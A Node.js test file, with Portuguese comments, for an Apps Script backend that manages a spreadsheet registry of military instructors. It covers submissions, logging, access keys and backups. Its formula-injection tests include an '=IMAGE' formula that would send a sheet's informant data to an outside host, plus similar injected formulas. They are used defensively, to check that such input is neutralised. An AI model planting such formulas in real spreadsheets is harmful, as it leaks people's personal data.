// Teste de integração do apps-script/Code.gs com serviços do Apps Script simulados em memória.
const test = require('node:test'); const assert = require('node:assert/strict');
const fs = require('node:fs'); const path = require('node:path'); const vm = require('node:vm'); const crypto = require('node:crypto');
const { CABECALHOS } = require('./backend.js');

const SRC = ['backend.js', 'core.js', 'mensagens.js', 'periodo.js', 'quadro.js', 'regras.js'];
const CODE = path.join(__dirname, '..', 'apps-script', 'Code.gs');

function faixa(aba, r, c, nr, nc) {
  return {
    getValues: () => Array.from({ length: nr }, (_, i) => Array.from({ length: nc }, (_, j) => {
      const l = aba.dados[r - 1 + i];
      return l && l[c - 1 + j] !== undefined ? l[c - 1 + j] : '';
    })),
    setValues(v) {
      v.forEach((linha, i) => {
        while (aba.dados.length < r + i) aba.dados.push([]);
        linha.forEach((x, j) => { aba.dados[r - 1 + i][c - 1 + j] = x; });
      });
      return this;
    },
    setNumberFormat(f) {
      for (let i = 0; i < nr; i++) aba.formatos[r + i] = f;
      return this;
    }
  };
}
function criarAba(nome, dados) {
  const aba = {
    dados,
    formatos: {},
    getName: () => nome,
    getLastRow: () => aba.dados.length,
    getLastColumn: () => Math.max(0, ...aba.dados.map((l) => l.length)),
    getRange: (r, c, nr = 1, nc = 1) => faixa(aba, r, c, nr, nc),
    getDataRange: () => faixa(aba, 1, 1, aba.dados.length, aba.getLastColumn()),
    appendRow(l) { aba.dados.push(l.slice()); return aba; }
  };
  return aba;
}

function criarPlanilha(ordemPassagens) {
  const abas = {};
  Object.keys(CABECALHOS).forEach((n) => { abas[n] = criarAba(n, [(n === 'Passagens' && ordemPassagens) || CABECALHOS[n].slice()]); });
  abas.Turmas.dados.push(['1998', 'Turma Teste']);
  const ss = { abas, ativa: null, selecao: [], dono: 'cinf.instrucoes@gmail.com',
    getSheetByName: (n) => abas[n] || null,
    getActiveSheet: () => ss.ativa,
    getId: () => 'ss-id', getName: () => 'Memória Instrutores C Inf',
    getOwner: () => (ss.dono ? { getEmail: () => ss.dono } : null) };
  ss.ativa = abas.Passagens;
  abas.Passagens.getActiveRangeList = () => ({ getRanges: () => ss.selecao.map(([r, n]) => ({ getRow: () => r, getNumRows: () => n })) });
  abas.Militares.getActiveRangeList = abas.Passagens.getActiveRangeList;
  abas.Alertas.getActiveRangeList = abas.Passagens.getActiveRangeList;
  return ss;
}

function criarDrive() {
  const arquivos = [];
  const pasta = { getFiles() { let i = 0; const vivos = arquivos.filter((a) => !a.lixo); return { hasNext: () => i < vivos.length, next: () => vivos[i++] }; } };
  const arquivo = (id, nome, criado) => ({ id, nome, criado, lixo: false, getId: () => id, getName: () => nome,
    getDateCreated: () => criado, setTrashed(v) { this.lixo = v; } });
  let n = 0;
  return {
    arquivos, arquivo,
    getFoldersByName: () => { let dado = false; return { hasNext: () => !dado, next: () => { dado = true; return pasta; } }; },
    createFolder: () => pasta,
    getFileById: (id) => arquivos.find((a) => a.id === id) ||
      { makeCopy: (nome) => { const f = arquivo('copia' + (++n), nome, new Date(2027, 0, 1 + n)); arquivos.push(f); return f; } }
  };
}

function ambiente({ ordemPassagens, lockOcupado, planilhaId, chaveGestor, semUi } = {}) {
  const ativa = criarPlanilha(ordemPassagens);
  const outra = criarPlanilha();
  const ss = planilhaId ? outra : ativa;
  const abas = ss.abas;
  const cache = new Map();
  const alertas = [];
  const gatilhos = [];
  const sessao = { efetivo: 'cinf.instrucoes@gmail.com', ativo: 'curador@x.com' };
  const drive = criarDrive();
  const ui = { resposta: 'YES', alert: (...a) => { alertas.push(a.length > 1 ? a[1] : a[0]); return ui.resposta; }, ButtonSet: { YES_NO: 'YN' }, Button: { YES: 'YES' } };
  const props = new Map();
  if (planilhaId) props.set('PLANILHA_ID', planilhaId);
  if (chaveGestor !== undefined) props.set('CHAVE_GESTOR', chaveGestor);
  const registro = [];
  const ctx = vm.createContext({
    console: { error() {}, log() {} },
    SpreadsheetApp: { getActiveSpreadsheet: () => ativa, openById: () => outra,
      getUi: () => { if (semUi) throw new Error('Cannot call SpreadsheetApp.getUi() from this context.'); return ui; } },
    PropertiesService: { getScriptProperties: () => ({ getProperty: (k) => (props.has(k) ? props.get(k) : null), setProperty: (k, v) => { props.set(k, v); } }) },
    Logger: { log: (m) => registro.push(m) },
    Session: { getActiveUser: () => ({ getEmail: () => sessao.ativo }), getEffectiveUser: () => ({ getEmail: () => sessao.efetivo }) },
    DriveApp: drive,
    ScriptApp: { getProjectTriggers: () => gatilhos,
      newTrigger: (f) => { const t = { timeBased: () => t, everyDays: () => t, atHour: () => t, inTimezone: () => t,
        create: () => { gatilhos.push({ getHandlerFunction: () => f }); } }; return t; } },
    CacheService: { getScriptCache: () => ({ get: (k) => (cache.has(k) ? cache.get(k) : null), put: (k, v) => cache.set(k, v), remove: (k) => cache.delete(k) }) },
    LockService: { getScriptLock: () => ({ waitLock() { if (lockOcupado) throw new Error('timeout'); }, releaseLock() {} }) },
    ContentService: { MimeType: { JSON: 'json' }, createTextOutput: (s) => ({ conteudo: s, setMimeType() { return this; } }) },
    Utilities: { formatDate: () => '2026', getUuid: () => crypto.randomUUID() }
  });
  // Mesma ordem do Apps Script (alfabética), com Code.gs primeiro.
  vm.runInContext(fs.readFileSync(CODE, 'utf8'), ctx, { filename: 'Code.gs' });
  SRC.forEach((n) => vm.runInContext(fs.readFileSync(path.join(__dirname, n), 'utf8'), ctx, { filename: n }));
  const post = (corpo) => JSON.parse(ctx.doPost({ postData: { contents: typeof corpo === 'string' ? corpo : JSON.stringify(corpo) } }).conteudo);
  const get = (parameter) => JSON.parse(ctx.doGet({ parameter }).conteudo);
  const linhas = (n) => {
    const [cab, ...resto] = abas[n].dados;
    return resto.map((l) => Object.fromEntries(cab.map((h, i) => [h, l[i]])));
  };
  const linhasDe = (s2, n) => {
    const [cab, ...resto] = s2.abas[n].dados;
    return resto.map((l) => Object.fromEntries(cab.map((h, i) => [h, l[i]])));
  };
  return { abas, cache, post, get, linhas, ctx, ativa, outra, alertas, gatilhos, sessao, drive, linhasDe, props, ui, registro };
}

const AUTO = { tipo: 'REGISTRAR', idEnvio: 'teste-1',
  informante: { modo: 'PROPRIO', nomeGuerra: 'Silva', turma: 1998, whatsapp: '21999990000', chave: null, identidadesNoAparelho: [] },
  itens: [{ nomeGuerra: 'Silva', turma: 1998, ano: 2010, postos: ['Cap'], funcoes: ['INSTRUTOR'] },
    { nomeGuerra: 'Lima', turma: null, ano: 2010, postos: ['Cap'], funcoes: ['INSTRUTOR'] }] };

test('doPost: autocadastro grava, responde só a whitelist e é idempotente', () => {
  const amb = ambiente();
  amb.cache.set('dados', 'velho');
  const r = amb.post(AUTO);
  assert.equal(r.ok, true);
  assert.deepEqual(Object.keys(r).sort(), ['avisar', 'avisos', 'erros', 'informanteChave', 'itens', 'ok']);
  assert.match(r.informanteChave, /^m_[0-9a-f]{10}$/);
  assert.deepEqual(r.avisar, []);
  assert.equal(amb.cache.has('dados'), false);
  const ps = amb.linhas('Passagens');
  assert.equal(ps.length, 2);
  const propria = ps.find((p) => p.chave === r.informanteChave);
  assert.equal(propria.status, 'CONFIRMADO');
  assert.equal(propria.confirmado_por, 'AUTODECLARADO');
  assert.equal(propria.postos, 'Cap');
  assert.equal(amb.linhas('Militares').length, 2);
  assert.equal(amb.linhas('Informantes')[0].whatsapp, '5521999990000');
  assert.equal(amb.linhas('Log')[0].resultado, 'OK');

  const r2 = amb.post(AUTO);
  assert.equal(r2.ok, true);
  assert.equal(amb.linhas('Passagens').length, 2);
  assert.equal(amb.linhas('Militares').length, 2);
  assert.equal(amb.linhas('Log').length, 2);
});

test('doPost: recusado vai para o Log e o reenvio com o mesmo idEnvio é processado', () => {
  const amb = ambiente();
  const ruim = JSON.parse(JSON.stringify(AUTO));
  ruim.informante.whatsapp = '123';
  const r = amb.post(ruim);
  assert.equal(r.ok, false);
  assert.deepEqual(r.erros, ['Informe um WhatsApp válido']);
  assert.equal(amb.linhas('Passagens').length, 0);
  assert.match(amb.linhas('Log')[0].resultado, /^RECUSADO/);
  assert.equal(amb.post(AUTO).ok, true);
  assert.equal(amb.linhas('Passagens').length, 2);
});

test('doPost: JSON inválido e lock ocupado são recusados e registrados', () => {
  const amb = ambiente();
  assert.deepEqual(amb.post('{oops').erros, ['Envio inválido']);
  assert.equal(amb.linhas('Log')[0].json, '{oops');
  const ocupado = ambiente({ lockOcupado: true });
  const r = ocupado.post(AUTO);
  assert.equal(r.ok, false);
  assert.match(r.erros[0], /ocupado/);
  assert.equal(ocupado.linhas('Passagens').length, 0);
  assert.match(ocupado.linhas('Log')[0].resultado, /^RECUSADO/);
});

test('doPost: alertas vão para a aba Alertas e não para a resposta', () => {
  const amb = ambiente();
  const sub = JSON.parse(JSON.stringify(AUTO));
  sub.informante.identidadesNoAparelho = ['m_outro'];
  const r = amb.post(sub);
  assert.doesNotMatch(JSON.stringify(r), /APARELHO|5521/);
  assert.equal(amb.linhas('Alertas')[0].tipo, 'APARELHO_MULTIPLAS_IDENTIDADES');
  assert.equal(amb.linhas('Alertas')[0].resolvido, '');
});

const CHAVE_G = '0123456789abcdef0123456789abcdef';

test('doGet dados: com a chave do gestor, com cache de 300 s invalidado pelo POST', () => {
  const amb = ambiente({ chaveGestor: CHAVE_G });
  amb.post(AUTO);
  const d = amb.get({ acao: 'dados', chave: CHAVE_G });
  assert.equal(d.ok, true);
  assert.equal(d.anoAtual, 2026);
  assert.deepEqual(d.turmas, [{ ano: 1998, nome: 'Turma Teste' }]);
  assert.equal(d.publico.passagens.length, 2);
  assert.doesNotMatch(JSON.stringify(d), /5521|token|informadoPor/);
  assert.ok(amb.cache.has('dados'));
  amb.cache.set('dados', JSON.stringify({ ok: true, doCache: true }));
  assert.equal(amb.get({ acao: 'dados', chave: CHAVE_G }).doCache, true);
  amb.post(Object.assign({}, AUTO, { idEnvio: 'outro' }));
  assert.equal(amb.cache.has('dados'), false);
});

test('doGet confirmacao: token válido e inválido; ação desconhecida', () => {
  const amb = ambiente();
  const r = amb.post(AUTO);
  const lima = amb.linhas('Militares').find((m) => m.nome_guerra === 'LIMA');
  assert.deepEqual(r.avisar, []); // o link pessoal não sai na resposta do POST
  const c = amb.get({ acao: 'confirmacao', token: lima.token });
  assert.equal(c.ok, true);
  assert.deepEqual(Object.keys(c.militar).sort(), ['chave', 'nomeGuerra', 'turma']);
  assert.equal(c.passagens.length, 1);
  assert.equal(c.passagens[0].informadoPor, undefined);
  assert.equal(c.passagens[0].nota, undefined);
  assert.deepEqual(amb.get({ acao: 'confirmacao', token: 'x' }), { ok: false, erro: 'Link de confirmação inválido' });
  assert.equal(amb.get({ acao: 'outra' }).ok, false);
});

test('colunas fora da ordem do modelo: lê e grava pelo nome do cabeçalho', () => {
  const amb = ambiente({ ordemPassagens: CABECALHOS.Passagens.slice().reverse() });
  amb.post(AUTO);
  assert.equal(amb.abas.Passagens.dados[0][0], 'atualizado_em');
  const ps = amb.linhas('Passagens');
  assert.equal(ps.length, 2);
  assert.ok(ps.every((p) => p.ano === 2010 && p.funcoes === 'INSTRUTOR'));
  const contest = { tipo: 'CONTESTAR', idEnvio: 'c1', passagemId: ps[1].id, motivo: 'ANO', texto: 'Foi 2011',
    informante: Object.assign({}, AUTO.informante, { chave: null }) };
  assert.equal(amb.post(contest).ok, true);
  assert.equal(amb.linhas('Passagens').find((p) => p.id === ps[1].id).status, 'DIVERGENTE');
});

// ---------- Fix round 1 ----------

test('doPost: fórmula no corpo inválido e no nome vira texto neutralizado, com formato texto', () => {
  const amb = ambiente();
  const corpo = '=IMAGE("https://x/?"&Informantes!A2)';
  amb.post(corpo);
  const log = amb.abas.Log;
  assert.equal(log.dados[1][CABECALHOS.Log.indexOf('json')], "'" + corpo);
  assert.equal(log.formatos[2], '@');
  const sub = JSON.parse(JSON.stringify(AUTO));
  sub.itens[1].nomeGuerra = '=1+1';
  amb.post(sub);
  const mil = amb.abas.Militares.dados.find((l) => String(l[1]).includes('1+1'));
  assert.equal(mil[1], "'=1+1");
  // Leitura devolve o valor original (round-trip): o informante pode confirmar pelo token.
  const c = amb.get({ acao: 'confirmacao', token: mil[CABECALHOS.Militares.indexOf('token')] });
  assert.equal(c.militar.nomeGuerra, '=1+1');
});

test('doPost: lock ocupado grava no Log neutralizado e em formato texto', () => {
  const amb = ambiente({ lockOcupado: true });
  const sub = Object.assign({}, AUTO, { idEnvio: '=HYPERLINK("x")' });
  amb.post(sub);
  const linha = amb.abas.Log.dados[1];
  assert.equal(linha[CABECALHOS.Log.indexOf('id_envio')], "'=HYPERLINK(\"x\")");
  assert.equal(amb.abas.Log.formatos[2], '@');
});

test('doPost: excesso de tamanho é recusado antes do lock, com Log curto', () => {
  const amb = ambiente();
  const sub = JSON.parse(JSON.stringify(AUTO));
  sub.informante.nomeGuerra = 'x'.repeat(300);
  const r = amb.post(sub);
  assert.equal(r.ok, false);
  assert.match(r.erros[0], /longo demais/);
  const log = amb.linhas('Log')[0];
  assert.equal(log.id_envio, 'teste-1');
  assert.ok(log.json.length <= 2000);
  assert.equal(amb.linhas('Passagens').length, 0);
  const grande = amb.post('{"a":"' + 'y'.repeat(120000) + '"}');
  assert.match(grande.erros[0], /grande/);
  assert.ok(amb.linhas('Log')[1].json.length <= 2000);
});

test('menu usa a planilha ativa mesmo com PLANILHA_ID; doPost usa PLANILHA_ID', () => {
  const amb = ambiente({ planilhaId: 'outra' });
  amb.post(AUTO);
  assert.equal(amb.linhasDe(amb.outra, 'Passagens').length, 2);
  assert.equal(amb.linhasDe(amb.ativa, 'Passagens').length, 0);
  amb.ativa.abas.Passagens.dados.push(CABECALHOS.Passagens.map((h) => ({ id: 'pz', chave: 'm', ano: '2009', status: 'PENDENTE' })[h] || ''));
  amb.ativa.selecao = [[2, 1]];
  amb.ctx.curadoriaAprovar();
  const p = amb.linhasDe(amb.ativa, 'Passagens')[0];
  assert.equal(p.status, 'CONFIRMADO');
  assert.equal(p.confirmado_por, 'CURADOR:curador@x.com');
});

test('menu: lock ocupado mostra aviso amigável e não grava', () => {
  const amb = ambiente({ lockOcupado: true });
  amb.ativa.abas.Passagens.dados.push(CABECALHOS.Passagens.map((h) => ({ id: 'pz', status: 'PENDENTE' })[h] || ''));
  amb.ativa.selecao = [[2, 1]];
  amb.ctx.curadoriaAprovar();
  assert.match(amb.alertas[amb.alertas.length - 1], /ocupada/);
  assert.equal(amb.linhas('Passagens')[0].status, 'PENDENTE');
  amb.ativa.ativa = amb.ativa.abas.Militares;
  amb.ativa.abas.Militares.dados.push(['m_a', 'A'], ['m_b', 'B']);
  amb.ativa.selecao = [[2, 2]];
  amb.ctx.curadoriaMesclar();
  assert.match(amb.alertas[amb.alertas.length - 1], /ocupada/);
});

test('menu: mesclar remapeia referências na planilha', () => {
  const amb = ambiente();
  const m = amb.ativa.abas;
  m.Militares.dados.push(['m_a', 'A', '', '', 'ta'], ['m_b', 'B', '', '', 'tb']);
  const P = (o) => CABECALHOS.Passagens.map((h) => (o[h] === undefined ? '' : o[h]));
  m.Passagens.dados.push(P({ id: 'p1', chave: 'm_c', ano: '2009', postos: 'Cap', funcoes: 'INSTRUTOR', status: 'PENDENTE', informado_por: 'm_b' }));
  m.Informantes.dados.push(CABECALHOS.Informantes.map((h) => ({ whatsapp: '5521911112222', chave: 'm_b', modo: 'PROPRIO' })[h] || ''));
  amb.ativa.ativa = m.Militares;
  amb.ativa.selecao = [[2, 2]];
  amb.ctx.curadoriaMesclar();
  assert.equal(amb.linhas('Passagens')[0].informado_por, 'm_a');
  assert.equal(amb.linhas('Informantes')[0].chave, 'm_a');
});

test('instalarGatilhoBackup só para o dono da planilha', () => {
  const amb = ambiente();
  amb.sessao.efetivo = 'curador@x.com';
  amb.ctx.instalarGatilhoBackup();
  assert.equal(amb.gatilhos.length, 0);
  assert.match(amb.alertas[0], /cinf\.instrucoes@gmail\.com/);
  amb.sessao.efetivo = 'CINF.instrucoes@gmail.com';
  amb.ctx.instalarGatilhoBackup();
  assert.equal(amb.gatilhos.length, 1);
  amb.ctx.instalarGatilhoBackup();
  assert.equal(amb.gatilhos.length, 1);
  amb.ativa.dono = null;
  amb.gatilhos.length = 0;
  amb.ctx.instalarGatilhoBackup();
  assert.equal(amb.gatilhos.length, 0);
});

test('criarBackupDiario só manda para a lixeira cópias com o prefixo de backup', () => {
  const amb = ambiente();
  for (let i = 0; i < 30; i++) amb.drive.arquivos.push(amb.drive.arquivo('b' + i, 'Backup Memória C Inf — 2026-01-' + i, new Date(2026, 0, 1 + i)));
  amb.drive.arquivos.push(amb.drive.arquivo('alheio', 'Documento pessoal', new Date(2000, 0, 1)));
  amb.ctx.criarBackupDiario();
  const copia = amb.drive.arquivos.find((a) => a.id === 'copia1');
  assert.match(copia.nome, /^Backup Memória C Inf — /);
  assert.deepEqual(amb.drive.arquivos.filter((a) => a.lixo).map((a) => a.id), ['b0']);
});

// ---------- Dois links ----------

test('doGet dados: sem chave, chave errada ou chave não configurada => a mesma recusa, sem dados nem cache', () => {
  const RECUSA = { ok: false, erro: 'Acesso restrito' };
  [undefined, '', '   '].forEach((guardada) => {
    const amb = ambiente(guardada === undefined ? {} : { chaveGestor: guardada });
    amb.post(AUTO);
    amb.cache.set('dados', JSON.stringify({ ok: true, publico: { militares: [{ nomeGuerra: 'SILVA' }] } }));
    [{ acao: 'dados' }, { acao: 'dados', chave: '' }, { acao: 'dados', chave: 'x' }, { acao: 'dados', chave: guardada },
      { acao: 'dados', chave: 'null' }, { acao: 'dados', chave: 'undefined' }].forEach((p) => {
      assert.deepEqual(amb.get(p), RECUSA, JSON.stringify(p));
    });
  });
  const amb = ambiente({ chaveGestor: CHAVE_G });
  amb.post(AUTO);
  amb.cache.set('dados', JSON.stringify({ ok: true, doCache: true }));
  [{ acao: 'dados' }, { acao: 'dados', chave: 'errada' }, { acao: 'dados', chave: CHAVE_G + ' ' }, { acao: 'dados', chave: CHAVE_G.slice(1) }]
    .forEach((p) => { assert.deepEqual(amb.get(p), RECUSA); });
  assert.equal(amb.get({ acao: 'dados', chave: CHAVE_G }).doCache, true);
});

test('doGet basico: público, só turmas e ano atual', () => {
  const amb = ambiente();
  amb.post(AUTO);
  const d = amb.get({ acao: 'basico' });
  assert.deepEqual(d, { ok: true, turmas: [{ ano: 1998, nome: 'Turma Teste' }], anoAtual: 2026 });
});

test('doPost: reenvio do autocadastro devolve a chave do próprio; com outro WhatsApp, não', () => {
  const amb = ambiente();
  const r1 = amb.post(AUTO);
  const r2 = amb.post(AUTO);
  assert.equal(r2.ok, true);
  assert.deepEqual(r2.itens, []);
  assert.deepEqual(r2.avisar, []);
  assert.equal(r2.informanteChave, r1.informanteChave);
  assert.equal(amb.linhas('Passagens').length, 2);
  const intruso = JSON.parse(JSON.stringify(AUTO));
  intruso.informante.whatsapp = '21900001111';
  amb.post(Object.assign({}, intruso, { idEnvio: 'intruso-1' }));
  const roubo = amb.post(Object.assign({}, AUTO, { idEnvio: 'intruso-1' }));
  assert.equal(roubo.informanteChave, null);
  const paraOutro = JSON.parse(JSON.stringify(AUTO));
  paraOutro.informante.modo = 'PARA_OUTRO';
  assert.equal(amb.post(paraOutro).informanteChave, null);
});

test('menu: mostrar link do gestor cria a chave uma vez; trocar invalida o link antigo e o cache', () => {
  const amb = ambiente();
  amb.post(AUTO);
  amb.ctx.curadoriaMostrarLinkGestor();
  const k1 = amb.props.get('CHAVE_GESTOR');
  assert.match(k1, /^[0-9a-f]{32}$/);
  assert.ok(amb.alertas[0].indexOf('https://cinf-instrucoes.github.io/memoria-instrutores-cinf/#gestor/' + k1) >= 0);
  amb.ctx.curadoriaMostrarLinkGestor();
  assert.equal(amb.props.get('CHAVE_GESTOR'), k1);
  assert.equal(amb.get({ acao: 'dados', chave: k1 }).ok, true);
  assert.ok(amb.cache.has('dados'));
  amb.ui.resposta = 'NO';
  amb.ctx.curadoriaTrocarChaveGestor();
  assert.equal(amb.props.get('CHAVE_GESTOR'), k1);
  amb.ui.resposta = 'YES';
  amb.ctx.curadoriaTrocarChaveGestor();
  const k2 = amb.props.get('CHAVE_GESTOR');
  assert.notEqual(k2, k1);
  assert.equal(amb.cache.has('dados'), false);
  assert.ok(amb.alertas[amb.alertas.length - 1].indexOf('#gestor/' + k2) >= 0);
  assert.equal(amb.get({ acao: 'dados', chave: k1 }).ok, false);
  assert.equal(amb.get({ acao: 'dados', chave: k2 }).ok, true);
});

test('menu do gestor funciona sem interface (editor): mensagem vai para o registro de execução', () => {
  const amb = ambiente({ semUi: true });
  amb.ctx.curadoriaTrocarChaveGestor();
  const k = amb.props.get('CHAVE_GESTOR');
  assert.match(k, /^[0-9a-f]{32}$/);
  assert.ok(amb.registro[0].indexOf('#gestor/' + k) >= 0);
});
